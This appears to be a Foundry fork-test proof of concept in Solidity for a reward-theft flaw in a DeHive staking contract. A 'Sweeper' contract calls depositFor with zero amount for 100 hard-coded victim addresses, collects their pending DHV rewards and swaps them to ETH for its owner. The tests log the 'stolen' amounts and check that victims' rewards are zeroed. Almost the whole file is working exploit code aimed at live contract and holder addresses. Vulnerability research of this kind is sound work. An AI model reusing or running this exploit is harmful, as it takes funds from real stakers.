// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
import "forge-std/Test.sol";

interface IERC20X {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}
interface IStaking {
    function depositFor(uint256 _pid, uint256 _amount, address _user) external;
    function pendingRewards(uint256 _pid, address _user) external view returns (uint256[] memory);
    function userPoolAmount(uint256 _pid, address _user) external view returns (uint256);
    function claimRewards(uint256 _pid) external;
}
interface IRouter {
    function WETH() external pure returns (address);
    function swapExactTokensForETH(uint amountIn, uint amountOutMin, address[] calldata path, address to, uint deadline) external returns (uint256[] memory);
}

contract Sweeper {
    IStaking constant STAKING = IStaking(0x04595f9010F79422a9b411ef963e4dd1F7107704);
    IERC20X constant DHV = IERC20X(0x62Dc4817588d53a056cBbD18231d91ffCcd34b2A);
    IRouter constant ROUTER = IRouter(0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D);
    address payable public owner;
    uint256 public swept;

    constructor() { owner = payable(msg.sender); }

    function sweep(address[] calldata victims) external {
        for (uint256 i = 0; i < victims.length; i++) {
            STAKING.depositFor(0, 0, victims[i]);
        }
    }

    function sweepAndExit(address[] calldata victims) external {
        for (uint256 i = 0; i < victims.length; i++) {
            STAKING.depositFor(0, 0, victims[i]);
        }
        uint256 bal = DHV.balanceOf(address(this));
        swept = bal;
        if (bal > 0) {
            DHV.approve(address(ROUTER), bal);
            address[] memory path = new address[](2);
            path[0] = address(DHV);
            path[1] = ROUTER.WETH();
            ROUTER.swapExactTokensForETH(bal, 0, path, owner, block.timestamp);
        }
    }
    receive() external payable {}
}

contract DeHiveForkTest is Test {
    IStaking constant STAKING = IStaking(0x04595f9010F79422a9b411ef963e4dd1F7107704);
    IStaking constant POOLS = IStaking(0x4964B3B599B82C3FdDC56e3A9Ffd77d48c6AF0f0);
    IERC20X constant DHV = IERC20X(0x62Dc4817588d53a056cBbD18231d91ffCcd34b2A);
    address constant POOL_WHALE = 0x93D9c13829a604C34eDE73FB8E1BA924259374e8;
    address constant SMALL_VICTIM = 0xf6149F9e49d455AD634e07ff82cb4480B7415d91;

    function victims() internal pure returns (address[] memory a) {
        a = new address[](100);
        a[0] = 0x97b4a2Ec50036453D8A00424FeB4613E8Bc46775;
        a[1] = 0x5c8d40606E2D3854Ad8B15C26596d7485f8Ae2A7;
        a[2] = 0x2781bb9872CD3A0A7138939fe6FA89F5f0905D9F;
        a[3] = 0xEF512BeB56b5B52cE07cDA4c5Ac243DC9da20849;
        a[4] = 0x8E3960ec34dA976ea4550531d35eF1A9221258eC;
        a[5] = 0x122aa0EdCe31fAe1998ec7d547F28877fA547347;
        a[6] = 0x0cA6441bC30d47097C092cCA63F4D9034a99eF7D;
        a[7] = 0x0e999F0206cEa04B1839AdBE45325795CD67f550;
        a[8] = 0x1F89053487D700167965Ffb21163103B119DA61a;
        a[9] = 0xbf1801E681F13A697630a364396fA8Eb4B1987DD;
        a[10] = 0x85543D7e27553De6a82f31777af1d70c9202AA82;
        a[11] = 0xB0CF4244026550e79CA20CA4F703429032Fa81b6;
        a[12] = 0x3833F07dA6630F4bBc47276a067660887dF4A444;
        a[13] = 0x490E61177607Ac4a9126F767D319094010B74D0A;
        a[14] = 0x7Abd93F101025B38706F9097A725B7499F1Ef40a;
        a[15] = 0x1fA0E578286a69b841740B60FB0418eA0a1f5314;
        a[16] = 0x45b62511aFb17b6F3a21a39a24FaaBDb847346Ff;
        a[17] = 0xD027D447DB5d134A34426aA5f5C4435B00205F70;
        a[18] = 0x1eB39FD364D8e7B8Ba8bDA9922DAB881Fcdf9993;
        a[19] = 0xf2b5475F93Bf324a22B80Ae8CAED7D253a2B4946;
        a[20] = 0xD05D3bB121De1E01CAB2B8022A69a17f82b8cBFF;
        a[21] = 0x0C4A140ab6b87C75c72AecB3b9f8626f7d89C41E;
        a[22] = 0xe5ae1066a18173F145BBDF093a13bF75790F0C77;
        a[23] = 0xD8761C3D1E1893aDD9eCa777ba8CE4468e52334B;
        a[24] = 0x9DbaB0fEf899a50EF0540ec0Bc71D4a3A00c7916;
        a[25] = 0x55266362CfB4e36bAfa2ea37Dc9D23915AD0295B;
        a[26] = 0x42fCd8b8fd0F731548394cF372087bd252af7F17;
        a[27] = 0x76B47B4fc0F22fEC5b8CC5ff375Ed4c77DF4cf4A;
        a[28] = 0x2793F4b4e228f6abF38fCe5f701F0761940dFF38;
        a[29] = 0xf2FA85D51E0666e508b57649866Ef681e5563F57;
        a[30] = 0x90abc6Dd8FB20B9AdCc481aa8F36F1B76447cf04;
        a[31] = 0x1cD184157241c00675ECE3C3b15AEf486B0dB46D;
        a[32] = 0xbFbAecbC4266E8fcC52C6D1EF5e987932DCcBC5f;
        a[33] = 0x502E27618059ba6F76c349aF568148c64f4696d7;
        a[34] = 0xe4E75e91A1B37c6e33D131879A61E1cfB6f98536;
        a[35] = 0x4fE20B08879cd589320425143f5CE7dCB8E5b0d9;
        a[36] = 0x7410826b16F8DF09c41752B79432374b9bFa0ad1;
        a[37] = 0x0181Cbd219fe6c1D8B19269540c42eC52aE49E6B;
        a[38] = 0x49C5eE6d148B9842F7c2c7b5835643c15307014F;
        a[39] = 0x786C0D102ce06E06dbd1f1b31456b7CE48B9BfbA;
        a[40] = 0xe8E330ba8CAEF923d4c81B24c7BA0a8212863f22;
        a[41] = 0x92eEfa67Ab85949FdeC771d67cB4340a0b46b1F7;
        a[42] = 0xfb956980487B3359a7178E3fC592CA889F00Ea5c;
        a[43] = 0xEbc2011dE91670719f73E777FeDA780C0110C9c1;
        a[44] = 0x70e218b7F24BaB09FA322eD77B2f730A14C91788;
        a[45] = 0x131cf0Eb98422eA3b02677CC02dB027ba4A7c05A;
        a[46] = 0x6C23B526563DF0C2D78cF6732FC996E8f2CCde41;
        a[47] = 0x62C568aB3991Ae323f6f88566E483Cfa29590733;
        a[48] = 0x2d59E650a72e3A707cdF4eb74b5B9988586B2D3f;
        a[49] = 0x91E132bedDB26eF1A9e294579F408C45C5552314;
        a[50] = 0x365a0eD34d27aF39680ee6434fbb82B3517d6a9d;
        a[51] = 0x3BdDA985960F37dE51b2aC0a910494e0EE3b5878;
        a[52] = 0x801EDfE0A12df2720dD2f836f0245aa96FA6bdFD;
        a[53] = 0x64D5c10Dc712ef04cC1a65352AAC6E9ED8d55B8D;
        a[54] = 0xB30Fd5553229B804B660719AcB9F2691dfd994F7;
        a[55] = 0x497dDDdfC27ABE274089B338B0CBC0ECCb03E0C1;
        a[56] = 0xc0F618cbBF527cC72806b0Ca1F01Ee68bBf0bFd3;
        a[57] = 0xf968987935A352387CC665b0d61EAE806c2963ba;
        a[58] = 0x7cd1D6919D8D80f6B9da8ac6f05B5E11AB9323a9;
        a[59] = 0x7a62d6b5Dd62cAD1B513a0B16A338883bD92c2ad;
        a[60] = 0xA510dDcCBE476D17C2b0fc0Fdf5E462202a5417e;
        a[61] = 0x34f6682C5cc707eEe281079e2FdA309FEEE85cB4;
        a[62] = 0x5E8DFEcf4688888a3eBdaD4d68aE83E852c1EC7c;
        a[63] = 0xCD75C47B2Ec49E92cC673269B53d1A75D023DfC9;
        a[64] = 0x5B5af405d6Cb69d5Faf83975386FeA2e06052B82;
        a[65] = 0x37DD4E5111c436147B1FF6821983BCf81fb23352;
        a[66] = 0x058C01131E43B7b8AAa290Ddf4191EA3FA3bc57D;
        a[67] = 0x42c0D0c0B39DEcbbeC20c93076e675124CBE9711;
        a[68] = 0xFFB40f9c851023C3DfD94C7f189E65D5AdE51c27;
        a[69] = 0xe4F6F321D93E59f2921469CC0CaE1CE54a4DB7f8;
        a[70] = 0x73d92047707737f845cf2d96F4E30b169C110EaC;
        a[71] = 0xd64507a0479c95aD5107618eCB8131cA6B91A15f;
        a[72] = 0x8094cdA171D87D77a004A16289dC442c779f358c;
        a[73] = 0x9920c45570dC76ACb48b215308B7D3791E3518ce;
        a[74] = 0x10231Ae5948a8E6711bB975b54738DE273824a43;
        a[75] = 0x68A2BdD561440692cA7B206EFC7B92B23C4FAf44;
        a[76] = 0x846Bf11aA3232D2DF809B973cE329c280cE82CFb;
        a[77] = 0xF6D45d197f1F97D992DeD9130E11679eAC436eBd;
        a[78] = 0x96a8Fc0be608f3C356EAB0888E3A3345992AC414;
        a[79] = 0x46A38912E334166845f53dBC89393f48a7aa7124;
        a[80] = 0x94d54E86c101e8e3E9427C7375BE56140fc21116;
        a[81] = 0x65798E5C90a332bBFa37C793F8847c441dF42D44;
        a[82] = 0x2a55e0C4f49e848007547ded5f9bc2c77fe736D4;
        a[83] = 0x3DbAac93674b7399D552c37d637B350349eFEd8c;
        a[84] = 0x89deCb55EB316725B6fdD09BEF92f45d8fCcD5b9;
        a[85] = 0xE8f5f8627551F21d71eD3dbDfa116866e944bE44;
        a[86] = 0xdC7Aa225964267c7E0EfB35f4931426209E90312;
        a[87] = 0xB74F16544E61D99deb2e671EC94068F81c439cBD;
        a[88] = 0xeb3B8aaDE9Aae399a7c6E738b9393c2A22b636C1;
        a[89] = 0xe133790C567c11C0A7259218E3cAb4024C332e6b;
        a[90] = 0x6EEB2E2B965B90b33114FB12955Df0cA3eC37078;
        a[91] = 0x887C3599c4826F7b3cDe82003b894430F27d5b92;
        a[92] = 0x4d5e4De46D838AE87429B919B0E4C84DA0795996;
        a[93] = 0xf5A867A28092FE8146F30A343403d5ab52B7AFb9;
        a[94] = 0xAf9b8f51802eD65f80f96D84CA6BAaE1b5f92E2F;
        a[95] = 0x638AFc03BB8406286230Ef105877bee975ea2D55;
        a[96] = 0x3Fd9F14c125Ed92Ea43D96B6e79cab3917E156e1;
        a[97] = 0xDAf774b23aFFAD47E0962386B589e5E736ae542C;
        a[98] = 0x3195c3F94154364E897711e501e104f40D8e23fb;
        a[99] = 0xf4D762FafdDE96AfCB59375D7ca5F624D1E647Ac;
        return a;
    }

    receive() external payable {}


    function test_full_sweep_and_exit_gas() public {
        address[] memory vs = victims();
        uint256 dhvBefore = DHV.balanceOf(address(STAKING));
        uint256 ethBefore = address(this).balance;
        Sweeper sw = new Sweeper();
        uint256 g0 = gasleft();
        sw.sweepAndExit(vs);
        uint256 gasUsed = g0 - gasleft();
        uint256 dhvGain = sw.swept();
        uint256 ethGain = address(this).balance - ethBefore;
        uint256 dhvAfter = DHV.balanceOf(address(STAKING));
        emit log_named_uint("victims", vs.length);
        emit log_named_uint("gas_used_sweep_and_exit", gasUsed);
        emit log_named_uint("dhv_stolen_wei", dhvGain);
        emit log_named_uint("eth_out_wei", ethGain);
        emit log_named_uint("staking_dhv_before", dhvBefore);
        emit log_named_uint("staking_dhv_after", dhvAfter);
        assertEq(dhvBefore - dhvAfter, dhvGain, "balance delta matches gain");
        // all victim pending reset to 0
        uint256[] memory p = STAKING.pendingRewards(0, vs[0]);
        assertEq(p[0], 0, "victim pending reset");
    }

    function test_single_victim_gas_and_negative_control() public {
        address[] memory vs = victims();
        address victim = vs[0];
        uint256 p0 = STAKING.pendingRewards(0, victim)[0];
        uint256 b0 = DHV.balanceOf(address(this));
        uint256 g0 = gasleft();
        STAKING.depositFor(0, 0, victim);
        uint256 used = g0 - gasleft();
        uint256 gain = DHV.balanceOf(address(this)) - b0;
        assertEq(gain, p0, "exact pending paid to caller");
        // second call same victim: no additional DHV
        uint256 b1 = DHV.balanceOf(address(this));
        STAKING.depositFor(0, 0, victim);
        assertEq(DHV.balanceOf(address(this)), b1, "negative control: second call pays 0");
        emit log_named_uint("single_victim", victim == address(0) ? 0 : 1);
        emit log_named_uint("single_pending_wei", p0);
        emit log_named_uint("single_gain_wei", gain);
        emit log_named_uint("single_gas", used);
    }

    function test_stakingpools_whale_reverts_dust_succeeds() public {
        // whale pending exceeds contract DHV balance 0.999999999999914081 DHV
        uint256 whalePending = POOLS.pendingRewards(0, POOL_WHALE)[0];
        uint256 poolsBal = DHV.balanceOf(address(POOLS));
        emit log_named_uint("pools_whale_pending_wei", whalePending);
        emit log_named_uint("pools_dhv_balance_wei", poolsBal);
        assertGt(whalePending, poolsBal, "whale pending > balance");
        vm.expectRevert();
        POOLS.depositFor(0, 0, POOL_WHALE);
        // tiny pending victim succeeds (dust)
        uint256 smallPending = POOLS.pendingRewards(0, SMALL_VICTIM)[0];
        uint256 b0 = DHV.balanceOf(address(this));
        POOLS.depositFor(0, 0, SMALL_VICTIM);
        uint256 gain = DHV.balanceOf(address(this)) - b0;
        emit log_named_uint("pools_small_pending_wei", smallPending);
        emit log_named_uint("pools_small_gain_wei", gain);
        assertEq(gain, smallPending, "pools dust claim");
    }

    function test_fork_identities() public view {
        require(address(STAKING).code.length > 0, "staking code");
        uint256 stake = STAKING.userPoolAmount(0, 0x97b4a2Ec50036453D8A00424FeB4613E8Bc46775);
        require(stake > 0, "victim stake");
        require(DHV.balanceOf(address(STAKING)) > 0, "dhv bal");
    }
}
